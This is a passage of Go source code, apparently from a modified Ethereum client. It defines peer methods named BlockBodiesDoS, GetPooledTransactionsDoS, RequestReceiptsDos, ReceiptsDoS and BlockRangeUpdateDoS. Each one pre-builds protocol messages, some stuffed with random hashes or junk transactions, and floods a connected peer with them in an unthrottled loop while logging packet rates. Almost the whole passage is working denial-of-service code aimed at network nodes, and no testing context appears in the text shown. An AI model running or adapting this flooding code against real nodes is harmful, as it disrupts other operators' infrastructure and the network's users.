			duration := time.Since(startTime).Seconds()
			avgRate := float64(packetCount) / duration
			p.Log().Error("Stopping RequestBodiesDos", "totalPackets", packetCount, "duration", duration, "avgRate", avgRate)
			return nil
		case <-ticker.C:
			currentTime := time.Now()
			elapsed := currentTime.Sub(lastLogTime).Seconds()
			packetsSent := packetCount - lastPacketCount
			rate := float64(packetsSent) / elapsed
			totalDuration := currentTime.Sub(startTime).Seconds()
			avgRate := float64(packetCount) / totalDuration
			p.Log().Info("RequestBodiesDos packet rate",
				"packetsLastSecond", packetsSent,
				"ratePerSecond", rate,
				"totalPackets", packetCount,
				"avgRatePerSecond", avgRate,
				"duration", totalDuration)
			lastPacketCount = packetCount
			lastLogTime = currentTime
		default:
			err := p2p.Send(p.rw, GetBlockBodiesMsg, packet)
			if err != nil {
				p.Log().Error("Failed to send RequestBodiesDos message", "err", err)
				return err
			}
			packetCount++
		}
	}
}

func (p *Peer) BlockBodiesDoS(stopCh <-chan struct{}, count int) error {
	p.Log().Debug("Starting BlockBodiesDoS")

	// Pre-generate block bodies as RLP
	// Use a simple struct matching BlockBody wire format
	type dosBody struct {
		Txs    []*types.Transaction
		Uncles []*types.Header
	}

	bodyCount := count
	bodiesRLP := make([]rlp.RawValue, bodyCount)
	for i := 0; i < bodyCount; i++ {
		var to common.Address
		rand.Read(to[:])
		var rBytes, sBytes [32]byte
		rand.Read(rBytes[:])
		rand.Read(sBytes[:])
		rBytes[0] &= 0x7f
		sBytes[0] &= 0x7f
		r := new(big.Int).SetBytes(rBytes[:])
		s := new(big.Int).SetBytes(sBytes[:])
		tx := types.NewTx(&types.LegacyTx{
			Nonce:    uint64(rand.Int63()),
			GasPrice: big.NewInt(1e9),
			Gas:      21000,
			To:       &to,
			Value:    big.NewInt(0),
			V:        big.NewInt(27),
			R:        r,
			S:        s,
		})
		body := dosBody{Txs: []*types.Transaction{tx}}
		encoded, err := rlp.EncodeToBytes(&body)
		if err != nil {
			return fmt.Errorf("failed to RLP encode body: %w", err)
		}
		bodiesRLP[i] = encoded
	}

	packet := &BlockBodiesRLPPacket{
		RequestId:              rand.Uint64(),
		BlockBodiesRLPResponse: bodiesRLP,
	}

	var packetCount uint64
	var lastPacketCount uint64
	startTime := time.Now()
	lastLogTime := time.Now()
	ticker := time.NewTicker(1 * time.Second)
	defer ticker.Stop()

	for {
		select {
		case <-stopCh:
			duration := time.Since(startTime).Seconds()
			avgRate := float64(packetCount) / duration
			p.Log().Error("Stopping BlockBodiesDoS", "totalPackets", packetCount, "duration", duration, "avgRate", avgRate)
			return nil
		case <-ticker.C:
			currentTime := time.Now()
			elapsed := currentTime.Sub(lastLogTime).Seconds()
			packetsSent := packetCount - lastPacketCount
			rate := float64(packetsSent) / elapsed
			totalDuration := currentTime.Sub(startTime).Seconds()
			avgRate := float64(packetCount) / totalDuration
			p.Log().Info("BlockBodiesDoS packet rate",
				"packetsLastSecond", packetsSent,
				"ratePerSecond", rate,
				"totalPackets", packetCount,
				"avgRatePerSecond", avgRate,
				"duration", totalDuration)
			lastPacketCount = packetCount
			lastLogTime = currentTime
		default:
			err := p2p.Send(p.rw, BlockBodiesMsg, packet)
			if err != nil {
				p.Log().Error("Failed to send BlockBodiesDoS message", "err", err)
				return err
			}
			packetCount++
		}
	}
}

func (p *Peer) GetPooledTransactionsDoS(stopCh <-chan struct{}, count int) error {
	p.Log().Debug("Starting GetPooledTransactionsDoS")

	// Pre-generate random tx hashes
	hashCount := count
	hashes := make(GetPooledTransactionsRequest, hashCount)
	for i := 0; i < hashCount; i++ {
		hashes[i] = common.HexToHash(fmt.Sprintf("0x%064x", rand.Int63()))
	}
	packet := &GetPooledTransactionsPacket{
		RequestId:                    rand.Uint64(),
		GetPooledTransactionsRequest: hashes,
	}

	var packetCount uint64
	var lastPacketCount uint64
	startTime := time.Now()
	lastLogTime := time.Now()
	ticker := time.NewTicker(1 * time.Second)
	defer ticker.Stop()

	for {
		select {
		case <-stopCh:
			duration := time.Since(startTime).Seconds()
			avgRate := float64(packetCount) / duration
			p.Log().Error("Stopping GetPooledTransactionsDoS", "totalPackets", packetCount, "duration", duration, "avgRate", avgRate)
			return nil
		case <-ticker.C:
			currentTime := time.Now()
			elapsed := currentTime.Sub(lastLogTime).Seconds()
			packetsSent := packetCount - lastPacketCount
			rate := float64(packetsSent) / elapsed
			totalDuration := currentTime.Sub(startTime).Seconds()
			avgRate := float64(packetCount) / totalDuration
			p.Log().Info("GetPooledTransactionsDoS packet rate",
				"packetsLastSecond", packetsSent,
				"ratePerSecond", rate,
				"totalPackets", packetCount,
				"avgRatePerSecond", avgRate,
				"duration", totalDuration)
			lastPacketCount = packetCount
			lastLogTime = currentTime
		default:
			err := p2p.Send(p.rw, GetPooledTransactionsMsg, packet)
			if err != nil {
				p.Log().Error("Failed to send GetPooledTransactionsDoS message", "err", err)
				return err
			}
			packetCount++
		}
	}
}

func (p *Peer) RequestReceiptsDos(stopCh <-chan struct{}, count int) error {
	p.Log().Debug("Starting RequestReceiptsDos")

	// Pre-generate random block hashes
	hashCount := count
	hashes := make(GetReceiptsRequest, hashCount)
	for i := 0; i < hashCount; i++ {
		hashes[i] = common.HexToHash(fmt.Sprintf("0x%064x", rand.Int63()))
	}
	packet := &GetReceiptsPacket{
		RequestId:          rand.Uint64(),
		GetReceiptsRequest: hashes,
	}

	var packetCount uint64
	var lastPacketCount uint64
	startTime := time.Now()
	lastLogTime := time.Now()
	ticker := time.NewTicker(1 * time.Second)
	defer ticker.Stop()

	for {
		select {
		case <-stopCh:
			duration := time.Since(startTime).Seconds()
			avgRate := float64(packetCount) / duration
			p.Log().Error("Stopping RequestReceiptsDos", "totalPackets", packetCount, "duration", duration, "avgRate", avgRate)
			return nil
		case <-ticker.C:
			currentTime := time.Now()
			elapsed := currentTime.Sub(lastLogTime).Seconds()
			packetsSent := packetCount - lastPacketCount
			rate := float64(packetsSent) / elapsed
			totalDuration := currentTime.Sub(startTime).Seconds()
			avgRate := float64(packetCount) / totalDuration
			p.Log().Info("RequestReceiptsDos packet rate",
				"packetsLastSecond", packetsSent,
				"ratePerSecond", rate,
				"totalPackets", packetCount,
				"avgRatePerSecond", avgRate,
				"duration", totalDuration)
			lastPacketCount = packetCount
			lastLogTime = currentTime
		default:
			err := p2p.Send(p.rw, GetReceiptsMsg, packet)
			if err != nil {
				p.Log().Error("Failed to send RequestReceiptsDos message", "err", err)
				return err
			}
			packetCount++
		}
	}
}

func (p *Peer) ReceiptsDoS(stopCh <-chan struct{}, count int) error {
	p.Log().Debug("Starting ReceiptsDoS")

	// Pre-generate receipt lists
	listCount := count
	var receipts rlp.RawList[*ReceiptList]
	for i := 0; i < listCount; i++ {
		rl := NewReceiptList([]*types.Receipt{
			{Status: 1, CumulativeGasUsed: 21000},
		})
		receipts.Append(rl)
	}
	packet := &ReceiptsPacket{
		RequestId: rand.Uint64(),
		List:      receipts,
	}

	var packetCount uint64
	var lastPacketCount uint64
	startTime := time.Now()
	lastLogTime := time.Now()
	ticker := time.NewTicker(1 * time.Second)
	defer ticker.Stop()

	for {
		select {
		case <-stopCh:
			duration := time.Since(startTime).Seconds()
			avgRate := float64(packetCount) / duration
			p.Log().Error("Stopping ReceiptsDoS", "totalPackets", packetCount, "duration", duration, "avgRate", avgRate)
			return nil
		case <-ticker.C:
			currentTime := time.Now()
			elapsed := currentTime.Sub(lastLogTime).Seconds()
			packetsSent := packetCount - lastPacketCount
			rate := float64(packetsSent) / elapsed
			totalDuration := currentTime.Sub(startTime).Seconds()
			avgRate := float64(packetCount) / totalDuration
			p.Log().Info("ReceiptsDoS packet rate",
				"packetsLastSecond", packetsSent,
				"ratePerSecond", rate,
				"totalPackets", packetCount,
				"avgRatePerSecond", avgRate,
				"duration", totalDuration)
			lastPacketCount = packetCount
			lastLogTime = currentTime
		default:
			err := p2p.Send(p.rw, ReceiptsMsg, packet)
			if err != nil {
				p.Log().Error("Failed to send ReceiptsDoS message", "err", err)
				return err
			}
			packetCount++
		}
	}
}

func (p *Peer) BlockRangeUpdateDoS(stopCh <-chan struct{}) error {
	p.Log().Debug("Starting BlockRangeUpdateDoS")

	packet := &BlockRangeUpdatePacket{
		EarliestBlock:   0,
		LatestBlock:     uint64(rand.Int63()),
		LatestBlockHash: common.HexToHash(fmt.Sprintf("0x%064x", rand.Int63())),
	}

	var packetCount uint64
	var lastPacketCount uint64
	startTime := time.Now()
	lastLogTime := time.Now()
	ticker := time.NewTicker(1 * time.Second)
	defer ticker.Stop()

	for {
		select {
		case <-stopCh:
			duration := time.Since(startTime).Seconds()
			avgRate := float64(packetCount) / duration
			p.Log().Error("Stopping BlockRangeUpdateDoS", "totalPackets", packetCount, "duration", duration, "avgRate", avgRate)
			return nil
		case <-ticker.C:
			currentTime := time.Now()
			elapsed := currentTime.Sub(lastLogTime).Seconds()
			packetsSent := packetCount - lastPacketCount
			rate := float64(packetsSent) / elapsed
			totalDuration := currentTime.Sub(startTime).Seconds()
			avgRate := float64(packetCount) / totalDuration
			p.Log().Info("BlockRangeUpdateDoS packet rate",
				"packetsLastSecond", packetsSent,
				"ratePerSecond", rate,
				"totalPackets", packetCount,
				"avgRatePerSecond", avgRate,
				"duration", totalDuration)
			lastPacketCount = packetCount
			lastLogTime = currentTime
		default:
			err := p2p.Send(p.rw, BlockRangeUpdateMsg, packet)
			if err != nil {
				p.Log().Error("Failed to send BlockRangeUpdateDoS message", "err", err)
				return err
			}
			packetCount++
		}
	}
}
